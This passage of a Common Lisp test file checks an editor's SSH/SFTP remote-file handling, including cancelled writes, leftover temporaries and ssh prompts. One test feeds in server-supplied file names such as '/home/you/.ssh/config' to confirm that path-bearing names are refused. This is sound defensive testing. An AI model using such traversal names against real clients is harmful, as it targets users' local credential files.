                                                                               :partly (or partly (list nil)))))
                         (sb-posix:close fd)))))
              ;; the file opened found other than the one looked at
              (sb-int:encapsulate 'tuatara.defaults::sftp-attributes 'other
                                  (lambda (inner link path &rest arguments)
                                    (let ((attributes (apply inner link path arguments)))
                                      (if (getf arguments :handle)
                                          (list* :size 1 attributes)
                                          attributes))))
              (unwind-protect
                   (true (search "not the one found there" (upload)))
                (sb-int:unencapsulate 'tuatara.defaults::sftp-attributes 'other))
              (is string= "as it was" (file-text linked))
              ;; a write refused half-way, through a server that fails the first write
              (tuatara.defaults::close-remote-links)
              (setf tuatara.defaults::*ssh-program*
                    (put-program (merge-pathnames "ssh2" dir)
                                 (format nil "#!/bin/sh~%[ \"$1\" = -G ] && exec \"${0%/*}/ssh\" \"$@\"~%~
                                            if [ -e '~amore' ]; then exec '~a'; fi~%: > '~amore'~%~
                                              exec '~a' '~a' '~a'~%"
                                         there server there python (namestring proxy) server)))
              (let ((partly (list nil)))
                (false (eq :none (upload partly)))
                (true (car partly) "said to be partly written"))))
          ;; the next save asks, then writes it whole
          (setf tuatara.defaults::*ssh-program* (namestring (merge-pathnames "ssh" dir)))
          (let* ((file (concatenate 'string (namestring dir) "half.txt"))
                 (name (concatenate 'string "/ssh:box:" file)))
            (alexandria:write-string-into-file "first" file)
            (unwind-protect
                 (progn
                   (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                   (setf (tuatara.defaults::remote-file-partly
                          (tuatara.defaults::buffer-remote (remote-buffer-of name)))
                         t)
                   (alexandria:write-string-into-file "fir" file :if-exists :supersede)
                   (let ((details nil))
                     (remote-session (format nil "C-x b ~a RET M->" (typed-keys "half.txt")) (typed-keys "!") "C-x C-s"
                                     (list :until (lambda ()
                                                    (let ((question (tuatara.buffer:find-buffer "*Question*")))
                                                      (setf details (and question
                                                                         (tuatara.buffer:buffer-string question)))
                                                      (search "Write this text over"
                                                              (or (tuatara.command:editor-minibuffer-prompt
                                                                   tuatara.command:*editor*)
                                                                  "")))))
                                     "y e s RET"
                                     (list :until (lambda () (string= "first!" (file-text file)))))
                     (true (search "partly written" (or details "")) "~s" details))
                   (is string= "first!" (file-text file))
                   (false (tuatara.defaults::remote-file-partly
                           (tuatara.defaults::buffer-remote (remote-buffer-of name)))))
              (kill-remote-buffers)))))))

(define-test (remote-files new-file-made-where-none-fits-beside)
  ;; a new file there that cannot have a file made beside it is made itself, or refused for what it is
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (local (concatenate 'string there "local.txt"))
               (closed (concatenate 'string there "closed/"))
               (long (make-string 250 :initial-element #\a)))
          (alexandria:write-string-into-file "hello" local)
          (ensure-directories-exist closed)
          (sb-posix:chmod closed #o555)
          (unwind-protect
               (let ((said (remote-failure (lambda () (tuatara.defaults::remote-copy-up
                                                       local (format nil "/ssh:box:~anew.txt" closed))))))
                 (true (search "permission denied" said) "~a" said))
            (sb-posix:chmod closed #o755))
          (is eq :none (remote-failure (lambda () (tuatara.defaults::remote-copy-up
                                                   local (format nil "/ssh:box:~a~a" there long)))))
          (is string= "hello" (file-text (concatenate 'string there long)))))))

(define-test (remote-files connection-kept-after-a-failure-of-its-own)
  ;; a failure that is no fault of the connection, as reading a directory as a file, leaves it open
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (link (tuatara.defaults::sftp-link "box"))
               (fd (sb-posix:open (concatenate 'string there "copy") (logior sb-posix:o-creat sb-posix:o-rdwr) #o600)))
          (ensure-directories-exist (merge-pathnames "d/" dir))
          (tuatara.defaults::remote-attributes "box" there)
          (let ((generation (tuatara.defaults::sftp-link-generation link)))
            (unwind-protect
                 (true (search "it is not a file"
                               (remote-failure (lambda () (tuatara.defaults::remote-download
                                                           "box" (concatenate 'string there "d") fd)))))
              (sb-posix:close fd))
            (is = generation (tuatara.defaults::sftp-link-generation link))
            (true (tuatara.defaults::sftp-link-fd link))
            (true (tuatara.defaults::remote-attributes "box" there)))))))

(define-test (remote-files stopped-deletion-says-what-it-left)
  ;; a deletion there stopped says what was deleted stays deleted, not that a file under way was taken away
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((job (tuatara.defaults::make-remote-write-job nil nil nil nil)))
          (alexandria:write-string-into-file "x" (merge-pathnames "gone.txt" dir))
          (setf (car (tuatara.runtime:job-cancel job)) t)
          (let ((said (let ((tuatara.runtime:*job* job))
                        (handler-case (progn (tuatara.defaults::remote-rimu-work
                                              :delete (format nil "/ssh:box:~agone.txt" (namestring dir)) nil
                                              (lambda (&rest skipped) skipped))
                                             "deleted")
                          (error (condition) (princ-to-string condition))))))
            (true (search "what was deleted before stays deleted" said) "~a" said))))))

(define-test (remote-files stop-heard-while-taking-the-connection-back)
  ;; a transfer that gave the connection up for a moment stops when asked, while another holds it, and its
  ;; handle is closed once the connection is held again
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (big (concatenate 'string there "big.bin"))
               (job (tuatara.defaults::make-remote-write-job nil nil nil nil))
               (fd (sb-posix:open (concatenate 'string there "copy") (logior sb-posix:o-creat sb-posix:o-rdwr) #o600))
               (going (sb-thread:make-semaphore)) (held (sb-thread:make-semaphore)) (ended nil) (outcome nil))
          (with-open-file (out big :direction :output :element-type '(unsigned-byte 8))
            (write-sequence (make-array (* 16 1024 1024) :element-type '(unsigned-byte 8) :initial-element 66) out))
          (unwind-protect
               (let ((reader (sb-thread:make-thread
                              (lambda ()
                                (let ((tuatara.runtime:*job* job))
                                  ;; slowed a little each lot, so that it is still under way when stopped
                                  (setf outcome (handler-case
                                                    ;; read a lot at a time, not in order, giving the
                                                    ;; connection up between lots
                                                    (tuatara.defaults::remote-download
                                                     "box" big fd
                                                     :arrival (tuatara.defaults::make-arrival (* 16 1024 1024))
                                                     :on-piece (lambda ()
                                                                              (sb-thread:signal-semaphore going)
                                                                              (sleep 0.02)))
                                                  (serious-condition (condition) condition))))
                                (setf ended (get-internal-real-time)))))
                     (holder nil))
                 (sb-thread:wait-on-semaphore going :timeout 10)
                 (setf holder (sb-thread:make-thread
                               (lambda ()
                                 (tuatara.defaults::call-with-sftp "box" there "hold"
                                                                   (lambda (link)
                                                                     (declare (ignore link))
                                                                     (sb-thread:signal-semaphore held)
                                                                     (sleep 3))))))
                 (true (sb-thread:wait-on-semaphore held :timeout 10) "the other took the connection")
                 (let ((stopped (get-internal-real-time)))
                   (setf (car (tuatara.runtime:job-cancel job)) t)
                   (sb-thread:join-thread reader :default nil :timeout 10)
                   (true (typep outcome 'tuatara.runtime:job-stopped) "~a" outcome)
                   ;; a hang guard, not a budget: on the coarse clock so that it fails wherever it runs
                   (true (and ended (< (- ended stopped) internal-time-units-per-second))
                         "stopped in ~,2f seconds" (and ended (/ (- ended stopped) internal-time-units-per-second))))
                 (sb-thread:join-thread holder :default nil :timeout 10)
                 ;; the handle the download left open is closed by the next work on the connection
                 (is = 1 (calls-of 'tuatara.defaults::sftp-let-go
                                   (lambda () (tuatara.defaults::remote-attributes "box" there)))))
            (sb-posix:close fd))))))

(define-test (remote-files candidates-hold-no-slash)
  ;; a name a server lists holding a / is no candidate: chosen, it would name a place here
  (sb-int:encapsulate 'tuatara.defaults::remote-listing 'names
                      (lambda (inner host directory)
                        (declare (ignore inner host directory))
                        (list (list "/home/you/.ssh/config") (list "x/~/notes.org") (list "plain.txt"))))
  (unwind-protect
       (is equal '("plain.txt")
           (mapcar #'tuatara.command:candidate-string
                   (tuatara.defaults::read-remote-candidates "/ssh:box:/srv/")))
    (sb-int:unencapsulate 'tuatara.defaults::remote-listing 'names)))

(define-test (remote-files kept-candidates-let-go)
  ;; the candidates of directories there are kept only while they may be given again
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (ensure-directories-exist (merge-pathnames "a/" dir))
        (ensure-directories-exist (merge-pathnames "b/" dir))
        (let ((tuatara.defaults::*remote-candidates-seconds* 0)
              (kept tuatara.defaults::**remote-candidates-kept**))
          (clrhash kept)
          (tuatara.defaults::remote-candidates (format nil "/ssh:box:~aa/" (namestring dir)))
          (sleep 0.01)
          (tuatara.defaults::remote-candidates (format nil "/ssh:box:~ab/" (namestring dir)))
          (is = 1 (hash-table-count kept))))))

(define-test (remote-files candidates-kept-from-when-read)
  ;; candidates of a directory slow to read are kept from when they were read, not from when the reading began
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (ensure-directories-exist (merge-pathnames "a/" dir))
        (let ((kept tuatara.defaults::**remote-candidates-kept**)
              (name (format nil "/ssh:box:~aa/" (namestring dir))))
          (clrhash kept)
          (sb-int:encapsulate 'tuatara.defaults::read-remote-candidates 'slow
                              (lambda (function directory) (sleep 0.3) (funcall function directory)))
          (unwind-protect
               (let ((before (get-internal-real-time)))
                 (tuatara.defaults::remote-candidates name)
                 (true (>= (- (car (gethash name kept)) before) (* 0.3 internal-time-units-per-second))))
            (sb-int:unencapsulate 'tuatara.defaults::read-remote-candidates 'slow))))))

(define-test (remote-files found-links-asked-together)
  ;; the links among files given on another machine are asked about in one go, each still told apart
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir)) (entries nil))
          (put-file (merge-pathnames "a.txt" dir) "a")
          (sb-posix:symlink "a.txt" (concatenate 'string there "one"))
          (sb-posix:symlink "gone" (concatenate 'string there "two"))
          (sb-posix:symlink "a.txt" (concatenate 'string there "three"))
          (is = 1 (calls-of 'tuatara.defaults::remote-link-details
                            (lambda ()
                              (setf entries (tuatara.defaults::remote-found-entries
                                             (concatenate 'string "/ssh:box:" there)
                                             '("one" "a.txt" "two" "three"))))))
          (is equal '("a.txt" nil "gone" "a.txt") (mapcar #'tuatara.io:listed-target entries))
          (is equal '(:regular nil nil :regular)
              (mapcar (lambda (entry)
                        (let ((stamp (tuatara.io:listed-target-stamp entry)))
                          (and stamp (tuatara.io:stamp-kind stamp))))
                      entries))
          (tuatara.defaults::close-remote-links)))))

(define-test (remote-files safe-visit-reads-anew-while-an-ordinary-read-is-under-way)
  ;; asked for safely while a visit as usual is reading it, or has read it and is not taken in yet, a file is read
  ;; again whole over SFTP: no copy kept here is shown, no sum asked for, and what the other read is never shown
  (when (sftp-server-program)
    (with-stand-in-sftp (dir log)
      (let* ((name (format nil "/ssh:box:~a" (put-file (merge-pathnames "seized.txt" dir) "as seized")))
             (wait tuatara.defaults::*save-wait*) (sums 0) (kept nil) (jobs '()))
        (forget-files-and-lists)
        (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
        (kill-remote-buffers)
        (sb-int:encapsulate 'tuatara.defaults::server-sum 'counted
                            (lambda (function &rest arguments) (incf sums) (apply function arguments)))
        (sb-int:encapsulate 'tuatara.defaults::read-remote-copy 'noted
                            (lambda (function job) (push job jobs) (funcall function job)))
        (unwind-protect
             (progn
               (setf tuatara.defaults::*save-wait* 0)
               (remote-session (lambda ()
                                 (tuatara.defaults::visit-path name)
                                 (let ((job (find-if #'tuatara.defaults::remote-read-job-p tuatara.runtime:*jobs*)))
                                   (tuatara.runtime:wait-until
                                    (lambda () (not (tuatara.runtime:job-running-p job))) 20)
                                   (setf kept (tuatara.defaults::remote-read-job-kept job)
                                         sums 0))
                                 (tuatara.defaults::visit-path name :safe t))
                               (list :until (lambda () (remote-buffer-of name))))
               (true kept "the visit as usual took the copy kept here")
               (is = 2 (length jobs))
               (let ((buffer (remote-buffer-of name)) (safe (first jobs)))
                 (true (tuatara.io:safe-visit-p buffer))
                 (is string= "as seized" (tuatara.buffer:buffer-string buffer))
                 (true (tuatara.defaults::remote-read-job-safe safe))
                 (false (tuatara.defaults::remote-read-job-kept safe) "read anew, not the copy kept here")
                 (is eq buffer (tuatara.defaults::remote-read-job-replacement safe))
                 (is = 0 sums)
                 (is = 1 (count-if (lambda (buffer) (search "seized" (tuatara.buffer:buffer-name buffer)))
                                   tuatara.buffer:*buffers*))))
          (setf tuatara.defaults::*save-wait* wait)
          (sb-int:unencapsulate 'tuatara.defaults::server-sum 'counted)
          (sb-int:unencapsulate 'tuatara.defaults::read-remote-copy 'noted)
          (kill-remote-buffers)
          (forget-files-and-lists))))))

(define-test (remote-files link-to-a-closed-place-costs-only-its-own)
  ;; a link leading where the server lets nothing be examined is listed, the rest of the directory with it, as among
  ;; files given, and said to lead where nothing could be examined, not nowhere; when the links cannot be asked about
  ;; at all, that is said and the files stay
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir)) (closed (concatenate 'string there "closed"))
               (top (concatenate 'string "/ssh:box:" there)))
          (put-file (merge-pathnames "a.txt" dir) "a")
          (put-file (ensure-directories-exist (merge-pathnames "closed/x" dir)) "x")
          (sb-posix:symlink "closed/x" (concatenate 'string there "shut"))
          (sb-posix:symlink "a.txt" (concatenate 'string there "open"))
          (flet ((told (entries name)
                   (let ((entry (find name entries :key #'tuatara.io:listed-name :test #'string=)))
                     (and entry (list (tuatara.io:listed-target entry)
                                      (let ((stamp (tuatara.io:listed-target-stamp entry)))
                                        (and stamp (tuatara.io:stamp-kind stamp)))))))
                 (why (entries name)
                   (tuatara.defaults::rimu-unopenable-reason
                    (find name entries :key #'tuatara.io:listed-name :test #'string=))))
            (sb-posix:symlink "missing" (concatenate 'string there "lost"))
            (sb-posix:chmod closed 0)
            (unwind-protect
                 (let* ((listing (tuatara.defaults::remote-rimu-listing
                                  (tuatara.defaults::make-remote-rimu-source "box") top))
                        (entries (tuatara.defaults::rimu-listing-entries listing)))
                   (false (tuatara.defaults::rimu-listing-reason listing))
                   (true (told entries "a.txt"))
                   (is equal '("closed/x" nil) (told entries "shut"))
                   (is equal '("a.txt" :regular) (told entries "open"))
                   (is equal "where shut leads could not be examined (permission denied): closed/x"
                       (why entries "shut"))
                   (is equal "lost leads nowhere: missing" (why entries "lost"))
                   (let ((given (tuatara.defaults::remote-found-entries top '("shut" "a.txt" "open"))))
                     (is equal '("closed/x" nil) (told given "shut"))
                     (true (search "could not be examined (permission denied)" (why given "shut")))
                     (is equal '("a.txt" :regular) (told given "open"))))
              (sb-posix:chmod closed #o700))
            (sb-int:encapsulate 'tuatara.defaults::remote-link-details 'failing
                                (lambda (function &rest arguments)
                                  (declare (ignore function arguments))
                                  (error 'tuatara.io:file-system-error :operation "examine" :path "x"
                                         :reason "broken")))
            (unwind-protect
                 (with-messages-said (said)
                   (let ((given (tuatara.defaults::remote-found-entries top '("shut" "a.txt" "open"))))
                     (is = 3 (length given))
                     (is equal '("" nil) (told given "open"))
                     (is equal "where open leads could not be examined (broken)" (why given "open"))
                     (true (search "could not be read" (said)))))
              (sb-int:unencapsulate 'tuatara.defaults::remote-link-details 'failing)))
          (tuatara.defaults::close-remote-links)))))

(define-test (remote-files answer-of-another-kind-breaks-the-connection)
  ;; a server answering a request for attributes with names: the connection is taken for broken and closed, and the
  ;; file is one it told nothing of
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (put-file (merge-pathnames "a.txt" dir) "a")
        (sb-int:encapsulate 'tuatara.defaults::sftp-answer 'other-kind
                            (lambda (function &rest arguments)
                              (multiple-value-bind (kind said id) (apply function arguments)
                                (values (if (eq kind :attrs) :name kind) said id))))
        (unwind-protect
             (is equal '(:unknown)
                 (tuatara.defaults::remote-attributes-each
                  (list (concatenate 'string "/ssh:box:" (namestring dir) "a.txt")) :failures t))
          (sb-int:unencapsulate 'tuatara.defaults::sftp-answer 'other-kind))
        (tuatara.defaults::close-remote-links))))

(define-test (remote-files request-of-another-kind-refused-before-any-is-sent)
  ;; a lot holding a request whose answer does not stand apart is refused in words, before its first request is
  ;; sent
  (let ((sent 0))
    (sb-int:encapsulate 'tuatara.defaults::sftp-put-packet 'counted
                        (lambda (function &rest arguments)
                          (declare (ignore function arguments))
                          (incf sent)
                          sent))
    (unwind-protect
         (let ((refusal (handler-case (tuatara.defaults::sftp-ask-each
                                       nil '((:stat ("/a")) (:read ("handle" 0 10))) "/x" "read")
                          (tuatara.runtime:refusal (refusal) refusal))))
           (true (typep refusal 'tuatara.runtime:refusal))
           (true (search "read is not a request" (princ-to-string refusal)))
           (is = 0 sent))
      (sb-int:unencapsulate 'tuatara.defaults::sftp-put-packet 'counted))))

(define-test (remote-files handle-let-go-once)
  ;; a handle is closed on the server once, even when a stop is signalled and goes unhandled
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir)))
          (is = 1 (calls-of 'tuatara.defaults::sftp-let-go
                            (lambda ()
                              (remote-failure
                               (lambda ()
                                 (tuatara.defaults::call-with-sftp
                                  "box" there "list"
                                  (lambda (link)
                                    (tuatara.defaults::sftp-with-handle
                                     link :opendir (list there) there "list"
                                     (lambda (handle)
                                       (declare (ignore handle))
                                       (signal 'tuatara.runtime:job-stopped)
                                       :went-on)))))))))))))

(define-test (remote-files stopped-save-leaves-nothing-there)
  ;; a save stopped while its writes are unanswered leaves no new file there and the connection whole
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (local (concatenate 'string there "local.bin"))
               (sub (concatenate 'string there "sub/"))
               (size (* 4 1024 1024))
               (job (tuatara.defaults::make-remote-write-job nil nil nil nil))
               (writes 0))
          (ensure-directories-exist sub)
          (with-open-file (out local :direction :output :element-type '(unsigned-byte 8))
            (write-sequence (make-array size :element-type '(unsigned-byte 8) :initial-element 65) out))
          (let ((fd (sb-posix:open local sb-posix:o-rdonly)))
            (sb-int:encapsulate 'tuatara.defaults::sftp-put-packet 'stop
                                (lambda (inner link kind fields)
                                  (when (and (eq kind :write) (= (incf writes) 40))
                                    (setf (car (tuatara.runtime:job-cancel job)) t))
                                  (funcall inner link kind fields)))
            (unwind-protect
                 (let ((tuatara.runtime:*job* job))
                   (true (typep (handler-case (tuatara.defaults::remote-upload "box" (concatenate 'string sub "t.bin")
                                                                               fd size :expected (constantly nil))
                                  (serious-condition (condition) condition))
                                'tuatara.runtime:job-stopped)))
              (sb-int:unencapsulate 'tuatara.defaults::sftp-put-packet 'stop)
              (sb-posix:close fd)))
          (is string= "answered" (handler-case (and (tuatara.defaults::remote-attributes "box" there) "answered")
                                   (error (condition) (princ-to-string condition))))
          (is equal '() (mapcar #'file-namestring (uiop:directory-files sub)))))))

;; a new file made itself, no file fitting beside it, whose write is stopped while its writes are unanswered:
;; what is left there is said to be partly written
(define-test (remote-files stopped-new-file-said-partly-written)
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (local (concatenate 'string there "local.bin"))
               (target (concatenate 'string there (make-string 250 :initial-element #\b)))
               (size (* 4 1024 1024))
               (job (tuatara.defaults::make-remote-write-job nil nil nil nil))
               (partly (list nil))
               (writes 0))
          (with-open-file (out local :direction :output :element-type '(unsigned-byte 8))
            (write-sequence (make-array size :element-type '(unsigned-byte 8) :initial-element 65) out))
          (let ((fd (sb-posix:open local sb-posix:o-rdonly)))
            (sb-int:encapsulate 'tuatara.defaults::sftp-put-packet 'stop
                                (lambda (inner link kind fields)
                                  (when (and (eq kind :write) (= (incf writes) 40))
                                    (setf (car (tuatara.runtime:job-cancel job)) t))
                                  (funcall inner link kind fields)))
            (unwind-protect
                 (let ((tuatara.runtime:*job* job))
                   (true (typep (handler-case (tuatara.defaults::remote-upload "box" target fd size
                                                                               :expected (constantly nil)
                                                                               :partly partly)
                                  (serious-condition (condition) condition))
                                'tuatara.runtime:job-stopped)))
              (sb-int:unencapsulate 'tuatara.defaults::sftp-put-packet 'stop)
              (sb-posix:close fd)))
          (true (probe-file target) "a part is left there")
          (true (car partly) "said to be partly written")))))

;; a new file a write left there, the connection gone, is taken away the next time any session connects; a link,
;; a directory or a file another machine's line names is left as it is, and a line naming a file as no write names
;; one is never read
(define-test (remote-files left-file-taken-away-in-a-later-session)
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-fresh-state
        (with-stand-in-sftp (dir log)
          (let* ((there (namestring dir))
                 (list tuatara.defaults::*left-temporaries*))
            (flet ((there (name) (concatenate 'string there name)))
              (put-file (there "kept.txt") "as it was")
              (put-file (there ".kept.txt.3KQ9ZP0A1B2C7") "half a write")
              (put-file (there "target.txt") "not to go")
              (sb-posix:symlink (there "target.txt") (there ".link.txt.ABC1"))
              (ensure-directories-exist (there ".dir.txt.ABC2/"))
              (put-file (there ".named.txt") "named as no write names one")
              (put-file (there ".other.txt.ABC3") "on another machine")
              (put-file (tuatara.defaults::state-list-path list)
                        (format nil "# tuatara remote-left 1~%~{box~c~a~%~}elsewhere~c~a~%"
                                (loop for name in '(".kept.txt.3KQ9ZP0A1B2C7" ".link.txt.ABC1" ".dir.txt.ABC2"
                                                    ".named.txt")
                                      append (list #\Tab (there name)))
                                #\Tab (there ".other.txt.ABC3")))
              (is equal (list (list "box" (there ".kept.txt.3KQ9ZP0A1B2C7")) (list "box" (there ".link.txt.ABC1"))
                              (list "box" (there ".dir.txt.ABC2")) (list "elsewhere" (there ".other.txt.ABC3")))
                  (tuatara.defaults::state-list-entries list) "the line naming no left file not read")
              (true (tuatara.defaults::remote-attributes "box" there) "connected")
              (false (probe-file (there ".kept.txt.3KQ9ZP0A1B2C7")) "the left file taken away")
              (is string= "as it was" (file-text (there "kept.txt")))
              (true (sb-posix:lstat (there ".link.txt.ABC1")) "a link left as it is")
              (is string= "not to go" (file-text (there "target.txt")))
              (true (uiop:directory-exists-p (there ".dir.txt.ABC2/")) "a directory left as it is")
              (true (probe-file (there ".named.txt")) "a file no line names left")
              (true (probe-file (there ".other.txt.ABC3")) "another machine's file left")
              (is equal (list (list "elsewhere" (there ".other.txt.ABC3"))) (tuatara.defaults::state-list-entries list)
                  "only another machine's file still listed")))))))

;; a new file a write left there that cannot be taken away now, the work stopped, is kept for a later session
(define-test (remote-files left-file-kept-for-a-later-session)
  (with-fresh-state
    (let ((link (tuatara.defaults::make-sftp-link "box"))
          (job (tuatara.defaults::make-remote-write-job nil nil nil nil)))
      (setf (car (tuatara.runtime:job-cancel job)) t)
      (let ((tuatara.runtime:*job* job))
        (tuatara.defaults::sftp-take-away-new link "/srv/notes/.report.org.3KQ9ZP0A1B2C7" nil))
      (is equal '("/srv/notes/.report.org.3KQ9ZP0A1B2C7") (tuatara.defaults::sftp-link-left link))
      (is equal '(("box" "/srv/notes/.report.org.3KQ9ZP0A1B2C7"))
          (tuatara.defaults::state-list-entries tuatara.defaults::*left-temporaries*)))))

;;; What ssh asks, in the minibuffer

(defparameter *key-question*
  "The authenticity of host 'box (10.0.0.5)' can't be established.
ED25519 key fingerprint is SHA256:Xq9pLq3TgJzqK2w8mYb7Lk0dQmZp5nR1vYt3sJk0aB4.
Are you sure you want to continue connecting (yes/no/[fingerprint])? "
  "What OpenSSH asks of a machine whose key it has not seen.")

(defun asking-before (dir question)
  "Shell lines for a stand-in ssh in DIR that asks QUESTION as OpenSSH does,
through SSH_ASKPASS, writes the answer in said, and goes no further without one."
  (format nil "a=$(\"$SSH_ASKPASS\" '~a') || exit 255~%printf '%s\\n' \"$a\" > '~asaid'"
          (cl-ppcre:regex-replace-all "'" question (list "'\\''")) (namestring dir)))

(defun minibuffer-up-p ()
  "True while the running editor reads an answer ssh asked for in the minibuffer."
  (let ((editor (tuatara.command:running-editor)))
    (and (tuatara.command:editor-minibuffer-active editor)
         (tuatara.buffer:find-buffer "*Question*"))))

(defun failed-visits ()
  "The buffers of visits of n.txt on another machine that failed, saying why in the buffer."
  (remove-if-not (lambda (buffer)
                   (and (uiop:string-prefix-p "n.txt" (tuatara.buffer:buffer-name buffer))
                        (search "not connected" (tuatara.buffer:buffer-string buffer))))
                 tuatara.buffer:*buffers*))

(defun kill-failed-visits ()
  "Kill the buffers FAILED-VISITS gives, and those of visits that did not fail."
  (mapc #'tuatara.buffer:kill-buffer (failed-visits))
  (kill-remote-buffers))

(defun said-text (dir)
  "What the stand-in ssh got as an answer, in DIR, or NIL before it has one."
  (let ((file (merge-pathnames "said" dir)))
    (and (probe-file file) (uiop:read-file-string file))))

(define-test (remote-files ssh-password-asked-in-the-minibuffer)
  ;; ssh's question reaches the minibuffer from the job, naming the host; the answer goes to ssh and nowhere else
  (when (sftp-server-program)
    (let ((secret "hunter2-not-kept") (seconds tuatara.defaults::*remote-seconds*))
      (with-stand-in-sftp (dir log :before (asking-before dir "me@box's password: "))
        (let* ((there (namestring dir)) (file (concatenate 'string there "n.txt"))
               (name (concatenate 'string "/ssh:box:" file)))
          (alexandria:write-string-into-file "text" file)
          (setf tuatara.defaults::*remote-seconds* 3)
          (let ((tuatara.runtime:*debug-log-path* (namestring (merge-pathnames "debug.log" dir)))
                (tuatara-user:*debug-mode* t))
            (unwind-protect
                 (let ((frontend
                         (remote-session
                          (visit-keys name) (list :until #'minibuffer-up-p 30)
                          (list :wait 4) (typed-keys secret) "RET"
                          (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                    (and buffer (search "text" (tuatara.buffer:buffer-string buffer)))))
                                30))))
                   (true (tuatara.frontend.fake:fake-frame-showing frontend "The server asks: me@box's password"))
                   (is string= (format nil "~a~%" secret) (said-text dir))
                   (false (search secret (tuatara.buffer:buffer-string (tuatara.command::messages-buffer))))
                   (false (search secret (format nil "~s" tuatara.command::*minibuffer-history*)))
                   (when (probe-file (merge-pathnames "debug.log" dir))
                     (false (search secret (uiop:read-file-string (merge-pathnames "debug.log" dir)))))
                   ;; waiting on the person did not run out *REMOTE-SECONDS*
                   (true (search "text" (tuatara.buffer:buffer-string (remote-buffer-of name)))))
              (setf tuatara.defaults::*remote-seconds* seconds)
              (kill-remote-buffers))))))))

(define-test (remote-files ssh-key-question-typed)
  ;; a new host's key: the question with its fingerprint in full, typed yes or no; no connection without yes
  (when (sftp-server-program)
    (dolist (answer '("yes" "y" "no"))
      (with-stand-in-sftp (dir log :before (asking-before dir *key-question*))
        (let* ((there (namestring dir)) (file (concatenate 'string there "n.txt"))
               (name (concatenate 'string "/ssh:box:" file)))
          (alexandria:write-string-into-file "text" file)
          (unwind-protect
               (let ((frontend (remote-session (visit-keys name) (list :until #'minibuffer-up-p 30)
                                               (typed-keys answer) "RET"
                                               (list :until (lambda () (or (said-text dir)
                                                                           (failed-visits)))
                                                     30))))
                 (true (tuatara.frontend.fake:fake-frame-showing-across-rows
                        frontend "SHA256:Xq9pLq3TgJzqK2w8mYb7Lk0dQmZp5nR1vYt3sJk0aB4"))
                 (true (search "StrictHostKeyChecking=ask" (uiop:read-file-string log)))
                 (false (search "BatchMode" (uiop:read-file-string log)))
                 (if (string= answer "yes")
                     (is string= (format nil "yes~%") (said-text dir))
                     (false (said-text dir))))
            (kill-failed-visits)))))))

(define-test (remote-files ssh-question-given-up)
  ;; C-g answers nothing, and the connection fails, said plainly
  (when (sftp-server-program)
    (with-stand-in-sftp (dir log :before (asking-before dir "Enter passphrase for key '/h/.ssh/id': "))
      (let ((name (format nil "/ssh:box:~an.txt" (namestring dir))))
        (unwind-protect
             (progn
               (remote-session (visit-keys name) (list :until #'minibuffer-up-p 30) "C-g"
                               (list :until #'failed-visits 30))
               (true (failed-visits))
               (false (said-text dir))
               (false (remote-buffer-of name)))
          (kill-failed-visits))))))

(define-test (remote-files ssh-question-read-whole)
  ;; a question the script writes a line at a time, as the shell may, is put to you once and whole
  (with-test-directory (dir)
    (let ((asking (tuatara.defaults::open-ssh-asking (namestring dir) "box" :jump nil))
          (asked '())
          (lines (uiop:split-string *key-question* :separator '(#\Newline))))
      (sb-int:encapsulate 'tuatara.defaults::ask-ssh-person 'noted
                          (lambda (function asking text)
                            (declare (ignore function asking))
                            (push text asked)
                            nil))
      (unwind-protect
           (let ((writer (sb-thread:make-thread
                          (lambda ()
                            (with-open-file (out (merge-pathnames "question" dir) :direction :output
                                                 :if-exists :append :element-type '(unsigned-byte 8))
                              ;; the script's process ID first, then the question
                              (write-sequence (sb-ext:string-to-octets "12") out)
                              (write-byte 0 out)
                              (loop for (line . more) on lines
                                    do (write-sequence (sb-ext:string-to-octets
                                                        (if more (format nil "~a~%" line) line))
                                                       out)
                                       (finish-output out)
                                       (sleep 0.3))
                              (write-byte 0 out)
                              (finish-output out))))))
             (tuatara.io:wait-for-fds (list (tuatara.defaults::ssh-asking-question asking)) 10)
             (tuatara.defaults::answer-ssh-question asking)
             (sb-thread:join-thread writer)
             (is equal (list *key-question*) asked)
             (is = 1 (tuatara.defaults::ssh-asking-asked asking)))
        (sb-int:unencapsulate 'tuatara.defaults::ask-ssh-person 'noted)
        (tuatara.defaults::close-ssh-asking asking)))))

(defun write-questions (dir octets)
  "Write OCTETS, a list of strings and zero octets (0), into the pipe of questions in DIR in one write."
  (with-open-file (out (merge-pathnames "question" dir) :direction :output :if-exists :append
                                                        :element-type '(unsigned-byte 8))
    (write-sequence (apply #'concatenate '(vector (unsigned-byte 8))
                           (mapcar (lambda (part) (if (eql part 0) #(0) (sb-ext:string-to-octets part))) octets))
                    out)))

(define-test (remote-files ssh-questions-read-together-each-answered)
  ;; two questions read at once are each answered; a question cut off in time is answered to nobody, and its
  ;; rest is never taken for another
  (with-test-directory (dir)
    (let ((asking (tuatara.defaults::open-ssh-asking (namestring dir) "box" :jump nil))
          (asked '()) (sent '())
          (tuatara.defaults::*ssh-question-seconds* 1/5))
